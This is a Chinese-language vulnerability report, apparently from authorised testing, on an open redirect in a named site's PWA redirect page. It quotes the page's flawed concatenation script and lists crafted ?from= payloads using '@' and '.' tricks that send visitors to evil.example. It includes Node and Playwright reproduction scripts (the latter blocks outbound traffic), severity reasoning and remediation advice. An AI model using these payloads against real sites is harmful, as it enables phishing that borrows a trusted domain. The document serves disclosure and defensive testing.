# /pages/pc-pwa-redirect/index.html `?from=` 拼接式开放重定向

判据一句话：`location.href = window.origin + from.split('://')[1]`，只做字符串拼接，没有任何 host/白名单比对。

## 1. 前置条件

- 页面为 S3/Cloudflare 前置的静态资源，**匿名可读，无需登录、无需账号**；
- 浏览器支持 `window.origin`（现代 Chrome/Firefox/Safari 均可）；不支持时脚本抛错、不跳转；
- 受害者点开构造好的链接即可，不需要任何交互确认。

## 2. 入口与请求

```http
GET /pages/pc-pwa-redirect/index.html?from=https%3A%2F%2F%40<验证者域> HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```

实测回显（uuyl10.com，2026-11-10）：`HTTP/1.1 200 OK`，`Content-Length: 1067`，`X-Amz-Request-Id: Q5PGT3XGS9Q8YF60`。

页面内联脚本原文：

```js
var search = window.location.search,
    params = getSearchParams(search),
    from   = params.from,
    fromSearch = from.split('://')[1];

if (from && fromSearch) {
  location.href = origin + fromSearch;   // ← origin = window.origin，直接拼
} else {
  location.href = '/';
}
```

要点：
1. `from.split('://')[1]` 只丢掉前面那段，**保留 `@`、`.`、`\t` 等一切字符**；
2. `origin + fromSearch` 是字符串相加，不是 `new URL(...)` 后再校验，所以 `@` 进入 authority 段就成了 userinfo；
3. 全文无 `host` / `endsWith` / `indexOf(location.host)` / 白名单数组。

## 3. 本地复算（推荐首选，零出网）

```js
// sim_from.js —— 把目标页内联脚本原样复刻，再用 WHATWG URL 复算最终落点
// 用法: node sim_from.js 'from=https://@evil.example'
const qs        = process.argv[2] || 'from=https://@evil.example';
const params    = new URLSearchParams(qs);
const from      = params.get('from') || '';
const origin    = 'https://<target>';          // 浏览器里为 window.origin
const fromSearch = from.split('://')[1];       // 与页面同款切分

let target;
if (from && fromSearch) target = origin + fromSearch;
else                    target = '/';

const base     = new URL(origin);
const resolved = target.startsWith('/') ? new URL(target, origin) : new URL(target);
console.log(JSON.stringify({
  from, target,
  resolved: resolved.href,
  host: resolved.host,
  external: resolved.host !== base.host
}, null, 0));
```

实测输出（node v20.18.1）：

| from 取值 | target | resolved host | external |
| --- | --- | --- | --- |
| `https://@evil.example` | `https://uuyl10.com@evil.example` | `evil.example` | true |
| `https://.evil.example` | `https://uuyl10.com.evil.example` | `uuyl10.com.evil.example` | true |
| `https://evil.example` | `https://uuyl10.comevil.example` | `uuyl10.comevil.example` | true |
| `HTTPS://@evil.example` | `https://uuyl10.com@evil.example` | `evil.example` | true |
| `https://%09@evil.example` | `https://uuyl10.com\t@evil.example` | `evil.example` | true |
| `//evil.example` | `/` | `uuyl10.com` | false |
| `javascript:alert(1)` | `/` | `uuyl10.com` | false |
| `/home` | `/` | `uuyl10.com` | false |

`@` 变体的原理：WHATWG 解析把 `uuyl10.com` 当 userinfo、`evil.example` 当 host，受害者在地址栏只看到前缀是受信任域名（部分浏览器会把 userinfo 灰显/截断），实际连接 `<验证者域>:443`。

## 4. 浏览器级复现（可选，必须做流量约束）

受授权约束时应**禁止真实出网**：在 route 层 abort 所有非目标域请求，只看"是否发起外跳"。

```python
from playwright.sync_api import sync_playwright
import urllib.parse as up

TARGET = "https://<target>"
url = TARGET + "/pages/pc-pwa-redirect/index.html?from=" + up.quote("https://@evil.example", safe="")
navs, seen = [], []

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/local/bin/chromium", headless=True,
                          args=["--no-sandbox", "--disable-dev-shm-usage", "--ignore-certificate-errors"])
    ctx = b.new_context(ignore_https_errors=True)
    pg = ctx.new_page()

    def handler(route, req):
        if req.url.startswith(TARGET):
            route.continue_()
        else:
            seen.append(req.url)
            route.abort()          # 记录后阻断，绝不真实访问外域

    pg.route("**/*", handler)
    pg.on("framenavigated", lambda f: navs.append(f.url))
    pg.goto(url, wait_until="domcontentloaded", timeout=45000)
    pg.wait_for_timeout(3000)
    print("navs =", navs)
    print("blocked_egress =", seen)
    b.close()
```

阳性：`blocked_egress` 出现 `https://evil.example/`，`navs` 末项为外域或 `chrome-error://chromewebdata/`。
注意：此时 `pg.evaluate("location.href")` 报 `Execution context was destroyed, most likely because of a navigation` 是**正常阳性信号**。

## 5. 判据 / 失败时的常见原因

| 现象 | 原因与处理 |
| --- | --- |
| `curl` 直接请求看不出跳转 | 这是纯客户端逻辑，服务端一律 200 静态页；必须读内联脚本或跑浏览器 |
| 打开链接停在 `/` | `from` 里没有 `://`（如 `//host`、`/path`、`javascript:`），`split('://')[1]` 为 undefined，走 else 分支 |
| `from=https://evil.example` 落到 `uuyl10.comevil.example` 打不开 | 该变体依赖攻击者域有泛解析；改用 `https://@evil.example` 或 `https://.evil.example` |
| 参数被吃掉 | `@`、`#`、`&` 未 URL 编码；用 `urllib.parse.quote(v, safe='')` |
| `@` 变体在某个浏览器不跳 | 少数浏览器对 userinfo 做拦截/提示；以 WHATWG 解析 host 为准，并在报告里注明浏览器版本 |
| 脚本报 `origin is not defined` | 目标用了 `window.origin` 之外的名字；按实际页面源码取变量 |
| 页面升级后不再跳 | 修复通常变成 `new URL(from).origin === location.origin` 或只允许 `/` 开头相对路径；重新 grep 判断 |

## 6. 影响与边界（定级依据）

- **成立的是开放重定向（CWE-601）**：受信任域名 → 任意站点，可做钓鱼、下载引导、OAuth/落地页链路前置。
- **本目标不构成凭据外泄**：跳转 URL 不携带 token/cookie；响应无 `Referrer-Policy`（默认 `strict-origin-when-cross-origin`，跨站只发 origin），唯一 Cookie 为 `__cf_bm`（`HttpOnly; Domain=<target>`），不随外跳外泄。故按 medium 单独定级，不要上升到会话劫持。
- 不要把它和 postMessage 写登录态、bffApi 越权那类条目混为一谈：本条只影响浏览器顶层导航。
- 修复建议：解析后比对 origin 白名单，或仅接受以 `/` 开头的同源相对路径；显式拒绝含 `@`、`\`、`//`、控制字符的值。